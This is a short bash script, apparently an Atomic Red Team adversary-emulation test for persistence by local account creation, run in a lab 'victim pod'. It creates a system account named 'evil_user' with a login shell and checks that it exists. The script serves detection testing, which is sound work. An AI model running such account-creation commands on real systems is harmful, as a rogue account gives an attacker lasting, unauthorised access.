#!/bin/bash
# SPDX-License-Identifier: Apache-2.0
# Lab use only. Atomic Red Team T1136.001 test 1, in the victim pod.
# Exit 99: the technique did not take effect.
useradd -M -N -r -s /bin/bash -c evil_account evil_user
id evil_user >/dev/null || exit 99
